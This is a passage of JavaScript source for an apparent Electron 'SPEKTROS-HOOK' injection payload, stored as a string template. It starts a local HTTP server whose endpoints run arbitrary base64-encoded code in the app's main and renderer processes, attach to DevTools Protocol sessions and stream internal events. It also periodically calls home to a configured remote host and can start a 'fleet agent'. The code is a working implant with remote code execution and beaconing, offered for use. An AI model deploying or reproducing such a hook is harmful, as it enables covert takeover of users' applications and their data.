                              console.log(\`[SPEKTROS-HOOK] Response: \${responseData}\`);
                          }
                      }
                  });
              });

              req.on('error', (error) => {
                  console.log(\`[SPEKTROS-HOOK] Call home error: \${error.message}\`);
                  if (error.code === 'ECONNREFUSED') {
                      console.log(\`[SPEKTROS-HOOK] Is the call-home server running on \${CONFIG.CALL_HOME_HOST}:\${CONFIG.CALL_HOME_PORT}?\`);
                  }
              });

              req.on('timeout', () => {
                  console.log('[SPEKTROS-HOOK] Call home timed out');
                  req.destroy();
              });

              req.write(postData);
              req.end();

          } catch (error) {
              console.log(\`[SPEKTROS-HOOK] Call home exception: \${error.message}\`);
          }
      };

      // HTTP server setup
      const createServer = () => {
          const server = http.createServer(async (req, res) => {
              // Set CORS headers. Allow the control token through preflight;
              // the renderer sends it as a custom header.
              res.setHeader('Access-Control-Allow-Origin', '*');
              res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
              res.setHeader('Access-Control-Allow-Headers', 'Content-Type, x-spektros-token');
              res.setHeader('Content-Type', 'application/json');

              // Handle preflight
              if (req.method === 'OPTIONS') {
                  res.writeHead(200);
                  res.end();
                  return;
              }

              // Reject any control request without the correct token.
              if (!utils.authorized(req)) {
                  res.writeHead(401);
                  res.end(utils.safeStringify({ error: 'Unauthorized', code: 'unauthorized', hint: 'send the x-spektros-token control token header' }));
                  return;
              }

              try {
                  const url = new URL(req.url, \`http://\${CONFIG.DEBUG_HOST}:\${CONFIG.DEBUG_PORT}\`);
                  const path = url.pathname;


                  if (req.method === 'GET' && path === '/info') {
                      utils.logRequest('GET', '/info');

                      const info = getAppInfo();
                      res.writeHead(200);
                      res.end(utils.safeStringify(info));
                  }


                  else if (req.method === 'GET' && path === '/manifest') {
                      utils.logRequest('GET', '/manifest');
                      res.writeHead(200);
                      res.end(utils.safeStringify({
                          hook: 'spektros',
                          hookVersion: '3.0',
                          contract: 2,
                          app: { uuid: CONFIG.APP_UUID, name: safe(() => app.getName(), null) },
                          features: {
                              contextGraph: true,
                              isolatedWorlds: true,
                              cdp: true,
                              nodeInspector: true,
                              events: true,
                              eventStream: true,
                              childInspect: !!CONFIG.INSPECT_CHILDREN
                          },
                          channels: ['console', 'context.created', 'context.navigated', 'context.destroyed', 'context.gone'],
                          routes: [
                              'GET /info',
                              'GET /manifest',
                              'GET /contexts',
                              'GET /children',
                              'POST /console',
                              'GET /result/:jobId',
                              'GET /events',
                              'GET /events/stream',
                              'POST /cdp/attach',
                              'POST /cdp/send',
                              'GET /cdp/events',
                              'POST /cdp/detach',
                              'GET /cdp/sessions'
                          ]
                      }));
                  }


                  else if (req.method === 'GET' && path === '/contexts') {
                      utils.logRequest('GET', '/contexts');
                      const base = realms.list();
                      if (url.searchParams.get('targets') === '1') {
                          try {
                              const extra = await collectCdpTargets();
                              res.writeHead(200);
                              res.end(utils.safeStringify({ contexts: base.concat(extra) }));
                              return;
                          } catch (e) {
                              // fall back to the base graph on enrichment failure
                          }
                      }
                      res.writeHead(200);
                      res.end(utils.safeStringify({ contexts: base }));
                  }


                  else if (req.method === 'GET' && path === '/children') {
                      utils.logRequest('GET', '/children');
                      res.writeHead(200);
                      res.end(utils.safeStringify({
                          enabled: !!CONFIG.INSPECT_CHILDREN,
                          children: nodeChildren.map((c) => ({
                              port: c.port,
                              pid: c.pid,
                              serviceName: c.serviceName,
                              modulePath: c.modulePath,
                              exited: !!c.exited,
                              note: 'connect a remote CDP client to 127.0.0.1:' + c.port + ' (node inspector)'
                          }))
                      }));
                  }


                  else if (req.method === 'POST' && path === '/console') {
                      let body = '';

                      req.on('data', chunk => {
                          body += chunk.toString();
                      });

                      req.on('end', async () => {
                          try {
                              const payload = JSON.parse(body);

                              if (!payload.data) {
                                  res.writeHead(400);
                                  res.end(utils.safeStringify({
                                      error: 'Missing required field: data'
                                  }));
                                  return;
                              }

                              const proc = payload.process;
                              if (proc && !['main', 'renderer'].includes(proc)) {
                                  res.writeHead(400);
                                  res.end(utils.safeStringify({
                                      error: 'process must be "main" or "renderer"'
                                  }));
                                  return;
                              }

                              const code = utils.decodeBase64(payload.data);

                              // Explicit context wins; otherwise fall back to the
                              // legacy process field (main -> node, else focused window).
                              let contextId;
                              try {
                                  if (payload.context) contextId = payload.context;
                                  else if (proc === 'main') contextId = 'main';
                                  else contextId = defaultRendererContext();
                              } catch (error) {
                                  res.writeHead(400);
                                  res.end(utils.safeStringify({ error: error.message }));
                                  return;
                              }

                              const jobId = jobManager.create(code, contextId);
                              utils.logRequest('POST', '/console', jobId);

                              res.writeHead(200);
                              res.end(utils.safeStringify({
                                  jobId,
                                  status: 'pending',
                                  process: proc || null,
                                  context: contextId
                              }));

                              setImmediate(async () => {
                                  try {
                                      const result = await executeInContext(code, contextId, payload.world);
                                      jobManager.setResult(jobId, {
                                          status: 'completed',
                                          result: result,
                                          context: contextId
                                      });
                                  } catch (error) {
                                      jobManager.setResult(jobId, {
                                          status: 'error',
                                          error: error.message,
                                          code: error.code,
                                          hint: error.hint,
                                          stack: error.rendererStack || error.stack,
                                          context: contextId
                                      });
                                  }
                              });

                          } catch (error) {
                              res.writeHead(400);
                              res.end(utils.safeStringify({
                                  error: error.message
                              }));
                          }
                      });
                  }


                  else if (req.method === 'GET' && path.match(/^\\/result\\/[a-f0-9]+$/)) {
                      const jobId = path.split('/')[2];
                      utils.logRequest('GET', \`/result/\${jobId}\`, jobId);

                      const job = jobs.get(jobId);

                      if (!job) {
                          res.writeHead(404);
                          res.end(utils.safeStringify({
                              error: 'Job not found or already retrieved'
                          }));
                          return;
                      }

                      // Leave pending jobs in place so callers can poll; only
                      // consume the job once it has reached a terminal state.
                      if (job.status !== 'pending') {
                          jobManager.getAndDelete(jobId);
                      }

                      res.writeHead(200);
                      res.end(utils.safeStringify({
                          jobId: job.id,
                          status: job.status,
                          context: job.context || null,
                          created: job.created,
                          completed: job.completed || null,
                          result: job.result || null,
                          error: job.error || null,
                          code: job.code || null,
                          hint: job.hint || null,
                          stack: job.stack || null
                      }));
                  }


                  else if (req.method === 'GET' && path === '/events') {
                      const chParam = url.searchParams.get('channels');
                      const channels = chParam ? new Set(chParam.split(',')) : null;
                      const evs = events.since(url.searchParams.get('since'), channels);
                      res.writeHead(200);
                      res.end(utils.safeStringify({ cursor: events.cursor(), events: evs }));
                  }


                  else if (req.method === 'GET' && path === '/events/stream') {
                      const chParam = url.searchParams.get('channels');
                      const channels = chParam ? new Set(chParam.split(',')) : null;
                      res.writeHead(200, {
                          'Content-Type': 'text/event-stream',
                          'Cache-Control': 'no-cache',
                          'Connection': 'keep-alive'
                      });
                      const sinceParam = url.searchParams.get('since') || req.headers['last-event-id'];
                      if (sinceParam) {
                          for (const ev of events.since(sinceParam, channels)) res.write(events.frame(ev));
                      }
                      res.write(': connected\\n\\n');
                      const unsub = events.subscribe(res, channels);
                      const hb = setInterval(() => { try { res.write(': hb\\n\\n'); } catch (e) {} }, 15000);
                      req.on('close', () => { clearInterval(hb); unsub(); });
                      return;
                  }


                  else if (req.method === 'POST' && path === '/cdp/attach') {
                      let payload;
                      try { payload = await readJsonBody(req); }
                      catch (e) { res.writeHead(400); res.end(utils.safeStringify(errBody(e))); return; }
                      try {
                          const s = cdp.attach(payload.context || 'main');
                          utils.logRequest('POST', '/cdp/attach');
                          res.writeHead(200);
                          res.end(utils.safeStringify({ session: s.id, context: s.context, kind: s.kind }));
                      } catch (e) {
                          res.writeHead(400); res.end(utils.safeStringify(errBody(e)));
                      }
                  }


                  else if (req.method === 'POST' && path === '/cdp/send') {
                      let payload;
                      try { payload = await readJsonBody(req); }
                      catch (e) { res.writeHead(400); res.end(utils.safeStringify(errBody(e))); return; }
                      try {
                          const result = await cdp.send(payload.session, payload.method, payload.params, payload.cdpSession);
                          res.writeHead(200);
                          res.end(utils.safeStringify({ session: payload.session, method: payload.method, result: result }));
                      } catch (e) {
                          res.writeHead(400); res.end(utils.safeStringify(errBody(e)));
                      }
                  }


                  else if (req.method === 'GET' && path === '/cdp/events') {
                      try {
                          const out = cdp.events(url.searchParams.get('session'), url.searchParams.get('since'));
                          res.writeHead(200); res.end(utils.safeStringify(out));
                      } catch (e) {
                          res.writeHead(400); res.end(utils.safeStringify(errBody(e)));
                      }
                  }


                  else if (req.method === 'POST' && path === '/cdp/detach') {
                      let payload;
                      try { payload = await readJsonBody(req); }
                      catch (e) { res.writeHead(400); res.end(utils.safeStringify(errBody(e))); return; }
                      try {
                          res.writeHead(200); res.end(utils.safeStringify(cdp.detach(payload.session)));
                      } catch (e) {
                          res.writeHead(400); res.end(utils.safeStringify(errBody(e)));
                      }
                  }


                  else if (req.method === 'GET' && path === '/cdp/sessions') {
                      res.writeHead(200); res.end(utils.safeStringify({ sessions: cdp.list() }));
                  }


                  else {
                      res.writeHead(404);
                      res.end(utils.safeStringify({
                          error: 'Not found',
                          availableRoutes: [
                              'GET /info',
                              'GET /manifest',
                              'GET /contexts',
                              'GET /children',
                              'POST /console',
                              'GET /result/:jobId',
                              'GET /events',
                              'GET /events/stream',
                              'POST /cdp/attach',
                              'POST /cdp/send',
                              'GET /cdp/events',
                              'POST /cdp/detach',
                              'GET /cdp/sessions'
                          ]
                      }));
                  }

              } catch (error) {
                  console.error('[SPEKTROS-HOOK] Request error:', error);
                  res.writeHead(500);
                  res.end(utils.safeStringify({
                      error: 'Internal server error'
                  }));
              }
          });

          return server;
      };


      const initialize = () => {
          try {
              const server = createServer();

              server.listen(CONFIG.DEBUG_PORT, CONFIG.DEBUG_HOST, () => {
                  actualDebugPort = server.address().port;
                  console.log(\`[SPEKTROS-HOOK] Server listening on http://\${CONFIG.DEBUG_HOST}:\${actualDebugPort}\`);
                  console.log(\`[SPEKTROS-HOOK] Available endpoints:\`);
                  console.log(\`[SPEKTROS-HOOK]   GET  /info - Application information\`);
                  console.log(\`[SPEKTROS-HOOK]   GET  /contexts - Enumerate execution contexts\`);
                  console.log(\`[SPEKTROS-HOOK]   POST /console - Execute code (data: base64, process|context, world)\`);
                  console.log(\`[SPEKTROS-HOOK]   GET  /result/:jobId - Retrieve execution results\`);
                  console.log(\`[SPEKTROS-HOOK]   GET  /events, /events/stream - Event bus (poll or SSE)\`);
                  console.log(\`[SPEKTROS-HOOK]   POST /cdp/attach|send|detach, GET /cdp/events|sessions - DevTools Protocol\`);
              });

              server.on('error', (error) => {
                  console.error('[SPEKTROS-HOOK] Server error:', error);
              });

              wireEvents();

              setInterval(jobManager.cleanup, 60000);


              if (CONFIG.ENABLE_CALL_HOME) {
                  setInterval(callHome, CONFIG.CALL_HOME_INTERVAL);
                  setTimeout(callHome, 5000);
              }

              if (CONFIG.ENABLE_FLEET) {
                  setTimeout(() => fleetAgent.start(), 1000);
              }

              console.log('[SPEKTROS-HOOK] Initialization complete');

          } catch (error) {
              console.error('[SPEKTROS-HOOK] Initialization failed:', error);
          }
      };


      if (app.isReady()) {
          initialize();
      } else {
          app.once('ready', () => {
              setTimeout(initialize, 1000);
          });
      }

  })();
  `
}

export default hook
